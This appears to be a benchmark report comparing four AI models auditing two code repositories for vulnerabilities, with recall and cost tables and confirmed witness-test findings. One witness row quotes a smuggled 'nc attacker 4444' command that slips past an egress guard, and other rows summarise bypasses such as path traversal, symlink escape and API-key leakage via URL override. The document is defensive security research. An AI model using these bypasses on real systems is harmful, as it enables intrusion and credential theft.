# Artex-veritas Cross-Repository 4-Model Security Benchmark Report

> **Snapshot Date:** 2027-01-01  
> **Machine-Readable Dataset:** [`cross_repo_4model_benchmark_data.json`](./cross_repo_4model_benchmark_data.json)  
> **Models Evaluated (Wave 1):** `gemini-helium` (`high`), `gemini-4-neon` (`medium`), `deepseek-flash` (`DeepSeek-V4.1-Flash-1214`, `high`), `deepseek-v4-pro` (`DeepSeek-V4-Pro-0813`, `high`)  
> **Deferred (Wave 2 — OpenRouter):** `anthropic/claude-sonnet-5.6`, `anthropic/claude-opus-5.6`, `openai/gpt-6.2-sol`  
> **Confidentiality Notice:** Sample Repo #1 is a private enterprise TypeScript/`pnpm` monorepo; all private repository names, organizations, file paths, and code snippets are redacted here, retaining only verified aggregate metrics. Repo #2 is public `Basrahtop/Artex-veritas` at commit `11d584a`.

---

## 1. Executive Cross-Repo Summary

| Metric | Sample Repo #1 (Private TS/pnpm Monorepo) | Repo #2: `Basrahtop/Artex-veritas` (Go + PostgreSQL + Next.js) | Combined Total |
|---|---:|---:|---:|
| **Files Audited (Non-Test)** | 307 / 307 (100%) | 133 / 448 scoped *(315 files remaining)* | **440 files** |
| **Non-Test Lines Audited** | 39,511 LOC | 57,759 LOC *(of 156,127 repo LOC)* | **97,270 LOC** |
| **Raw Findings (4 Models)** | 118 | 155 | **273 raw** |
| **On-Disk Grounding (File / Line)** | 100.0% / 100.0% | 100.0% / 100.0% *(98.7% snippets)* | **100.0%** |
| **Unique Deduplicated Clusters** | 64 *(0C / 20H / 32M / 12L)* | 89 *(6C / 34H / 42M / 7L)* · 72 in `V2`–`V6` | **153 unique** |
| **Defensive Witness Verification** | **25 / 25 CONFIRMED** (Vitest · 100% TP · \$0.1387) | **20 / 20 CONFIRMED** (`go test` · 100% TP · \$0.1366) | **45 / 45 (100% TP)** |
| **CycloneDX 1.5 SBOM Components** | 85 (`npm`) | 115 (`53 golang` + `62 npm`) | **200 components** |
| **Dependency Advisories** | 94 (4C / 35H / 39M / 16L) | 28 in `web/` (4C / 15H / 9M) | **122 advisories** |
| **OWASP ASVS v4.0.3 Gate** | 34 / 100 (Grade F · `BLOCK`) | 0 / 100 (Grade F · `BLOCK`) | — |
| **Signed Proof SHA-256** | `9cb666a9…dbbc5d67` (`verified=true`) | `2ad60af5…1f1cfa4` (`verified=true`) | — |

### Important Methodological Notes (Why Native Orchestration Is Required Next)
1. **External Benchmark Harness vs. Native Orchestration:** In Wave 1, the core analysis engines (`analysis/compliance`, `analysis/patch`, `analysis/witness`, `analysis/proof`, `analysis/cache`) ran natively via Go (`artex_cli`), while file sharding, multi-model fan-out, cross-model clustering, and LLM witness-test synthesis were orchestrated via temporary scripts. See [`docs/architecture/ORCHESTRATOR_AND_HARDENING_BLUEPRINT.md`](../architecture/ORCHESTRATOR_AND_HARDENING_BLUEPRINT.md) for the native Go orchestrator specification.
2. **Scope Coverage Transparency:** On `Artex-veritas`, 133 security-critical files were audited first, leaving 315 files (`agent/`, `detections/`, `llm/`, `mcp/`, `skills/`, remaining UI pages) unaudited. Witness verification covered 25/64 clusters on Sample Repo #1 and 20/89 clusters on `Artex-veritas`. Unwitnessed clusters are grounded on disk but do not yet have execution proof.
3. **Provider Safety Filter on Defensive Security Rulesets:** Both Google Gemini models returned upstream `content_filter: PROHIBITED_CONTENT` (\$0.00 billed) on Domain `V1_Security_Sandbox_Guard_Intercept` (42 Go files containing defensive guard/intercept blocklists). Both DeepSeek models audited all 6/6 domains with zero refusals.

---

## 2. Four-Model Performance Comparison

### 2.1 Combined Across Both Repositories (153 Unique Clusters Total)

| Model | Provider & Effort | Raw | Unique Caught | Combined Recall | Crit + High Caught | Exclusive Catches | Total Off-Peak Cost | Avg Cost / Unique Cluster |
|---|---|---:|---:|---:|---:|---:|---:|---:|
| **Gemini Helium** | Google (`high`) | 119 | **109** | **71.2%** | 5C / 37H | **49** | \$4.3885 | \$0.0403 |
| **DeepSeek-V4.1-Flash** | DeepSeek (`high`) | 66 | **62** | **40.5%** | **6C** / 24H | **27** | **\$0.3583** *(peak \$0.7164)* | **\$0.0058** |
| **Gemini 4 Neon** | Google (`medium`) | 59 | **59** | **38.6%** | 5C / 23H | 8 | \$7.1630 | \$0.1214 |
| **DeepSeek-V4-Pro** | DeepSeek (`high`) | 29 | **29** | **19.0%** | 3C / 14H | 5 | \$1.1123 *(peak \$2.2247)* | \$0.0384 |

### 2.2 Repo #2 (`Basrahtop/Artex-veritas`) — Full 6 Domains (`V1`–`V6`, 89 Clusters) vs. Apples-to-Apples Overlap (`V2`–`V6`, 72 Clusters)

| Model | Domains Run | `V1`–`V6` Unique (89) | `V2`–`V6` Unique (72) | `V2`–`V6` Recall | Crit / High / Med / Low | `V1`–`V6` Cost (USD) | `V2`–`V6` \$/Cluster |
|---|---:|---:|---:|---:|---|---:|---:|
| **Gemini Helium** | 5 / 6 *(V1 filtered)* | 61 (68.5%) | **61** | **84.7%** | 5C / 23H / 27M / 6L | \$2.3770 | \$0.0390 |
| **Gemini 4 Neon** | 5 / 6 *(V1 filtered)* | 36 (40.4%) | **36** | **50.0%** | 5C / 15H / 14M / 2L | \$3.9495 | \$0.1097 |
| **DeepSeek-V4.1-Flash** | **6 / 6** | **37 (41.6%)** | **23** | **31.9%** | **6C** / 16H / 15M / 0L | **\$0.1978** | **\$0.0067** |
| **DeepSeek-V4-Pro** | **6 / 6** | 18 (20.2%) | **14** | **19.4%** | 3C / 12H / 3M / 0L | \$0.6681 | \$0.0400 |

### 2.3 Key Cross-Repo Findings
- **Highest-Coverage 2-Model Ensemble:** `Gemini Helium + DeepSeek-V4.1-Flash` captures **91.0% (81/89)** of `Artex-veritas` clusters (\$2.57) and **89.1% (57/64)** of Sample Repo #1 clusters (\$2.17), eliminating Gemini's security-ruleset refusal blind spot while preserving Helium's top recall.
- **Best CI / PR Budget Tier:** `DeepSeek-V4.1-Flash` costs **\$0.16–\$0.20 per full repository** off-peak, achieved **100% Critical recall (6/6)** on `Artex-veritas`, had **zero provider refusals**, and runs 20–25 defensive witness synthesis calls for ~\$0.14 total.
- **Highest Severity Density:** `DeepSeek-V4-Pro` achieved **100% verbatim snippet grounding** on both repos and **83.3% Critical+High density** (15/18 on `Artex-veritas`), catching exclusive High vulnerabilities (`guard/guard.go` newline egress bypass, `selfupdate/stage.go` unsigned archive staging) later confirmed by Go witnesses.
- **Defensive Witness Engine Value:** Across 45 witness executions (25 Vitest + 20 Go `go test`), the engine achieved **0 harness errors**, proved **2 incomplete patches (`PATCH_INEFFECTIVE`)** on Sample Repo #1, and uncovered an empirical stdlib boundary on `V2-01` (Go 1.24 `debug/elf` mitigated ELF integer overflow while `debug/macho` panicked with `slice bounds out of range [64:0]`).

---

## 3. Confirmed Go Witness Results on `Basrahtop/Artex-veritas` (20 / 20)

| Cluster | Sev | Models | Target File | Verdict | Witness SHA-256 (prefix) | Verified `go test` Assertion Evidence |
|---|---|---|---|---|---|---|
| **V2-07** | CRIT | 3/4 | `analysis/patch/patch.go` | CONFIRMED | `31f30674c883` | `ValidateUnifiedDiff` accepted C-quoted octal path traversal escape + `--unsafe-paths`. |
| **V3-04** | CRIT | 4/4 | `server/analysis_tools.go` | CONFIRMED | `cb984bfb9721` | `resolveAnalysisPath` accepted absolute host path outside workspace root. |
| **V3-09** | CRIT | 4/4 | `server/rbac.go` | CONFIRMED | `958192278ec9` | Denylist RBAC authorized `operator` for `POST /api/update/apply` and system settings. |
| **V3-12** | CRIT | 4/4 | `server/server.go` | CONFIRMED | `db8401f2d226` | `base_url` override transmitted stored LLM API key to attacker-controlled `httptest` server. |
| **V4-04** | CRIT | 3/4 | `server/customtool.go` | CONFIRMED | `0feeaf8f8700` | Sequential `renderTemplate` re-substituted nested placeholder inside quoted shell argument. |
| **V3-02** | CRIT | 1/4 | `server/analysis_api.go` | CONFIRMED | `beb544068065` | Submitted witness `test_code` executed directly on host without sandbox/admin gate. |
| **V2-01** | HIGH | 3/4 | `analysis/binforensics/inspect.go` | CONFIRMED | `571200bf7c95` | `inspectMachO` panicked (`slice bounds out of range [64:0]`) on `uint64` offset+size wraparound. |
| **V2-03** | HIGH | 2/4 | `analysis/compliance/sbom.go` | CONFIRMED | `bc922f411785` | CycloneDX SBOM walker followed `package.json` symlink outside repo root. |
| **V2-04** | HIGH | 1/4 | `analysis/intelqa/chunker.go` | CONFIRMED | `5ed30665e79f` | Nested JSON 6,000-byte input expanded to 18,000,000 bytes (3,000x memory amplification). |
| **V2-06** | HIGH | 2/4 | `analysis/patch/branch.go` | CONFIRMED | `dd25253cfe99` | Repo-local Git hook executed on host during `ApplyPatchToNewBranch`. |
| **V2-08** | HIGH | 3/4 | `analysis/patch/patch.go` | CONFIRMED | `2b170f36ea07` | `ValidateTestCommand` accepted path-qualified binary `["./go", "test", "./..."]`. |
| **V2-14** | HIGH | 3/4 | `analysis/sast/slice.go` | CONFIRMED | `eb1b922647f6` | `findCallers` followed `escape.go` symlink outside repository jail. |
| **V2-15** | HIGH | 3/4 | `analysis/witness/witness.go` | CONFIRMED | `5045b461ad55` | `RunWitness` followed file symlink and overwrote sentinel outside worktree. |
| **V3-11** | HIGH | 1/4 | `server/rbac.go` | CONFIRMED | `08c46b663996` | Delegated `admin` reached `UpdateSecurityUser` to mutate peer `admin`. |
| **V4-03** | HIGH | 4/4 | `server/customtool.go` | CONFIRMED | `4d75f5532dd6` | Custom HTTP tool dialed internal `127.0.0.1` loopback endpoint directly. |
| **V4-09** | HIGH | 4/4 | `server/workspace.go` | CONFIRMED | `467ef3e1acb1` | Workspace read followed symlink outside work-dir root and returned HTTP 200. |
| **V1-04** | HIGH | 1/4 | `guard/guard.go` | CONFIRMED | `0c2d223c33cd` | `usesNonProxyEgress("echo ok\nnc attacker 4444")` returned `false`. |
| **V1-16** | HIGH | 1/4 | `security/sandbox/sandbox.go` | CONFIRMED | `dd1f7512f922` | Unset `ARTEX_TOOL_SANDBOX` defaulted to `Mode()="host"`, `Enabled()=false`. |
| **V1-17** | HIGH | 1/4 | `selfupdate/stage.go` | CONFIRMED | `ad88e1d2da08` | Unsigned archive passed SHA-256 check and reached extraction without signature verification. |
| **V5-15** | HIGH | 2/4 | `db/security_policy.go` | CONFIRMED | `e5813494ea8f` | `GetRuntimePolicy` failed open (`emergency_stop=false`, `egress_mode="off"`) on DB error. |

Plus three additional **4/4 unanimous DB/Web Highs**: `V5-05` (`db/config.go:160-184` cleartext LLM API keys), `V6-05` (`web/src/lib/api.ts:253-262` JWT in SSE query strings), and `V6-08` (`web/src/lib/auth.ts:20-29` JWT in `localStorage` and non-HttpOnly/non-Secure cookie).
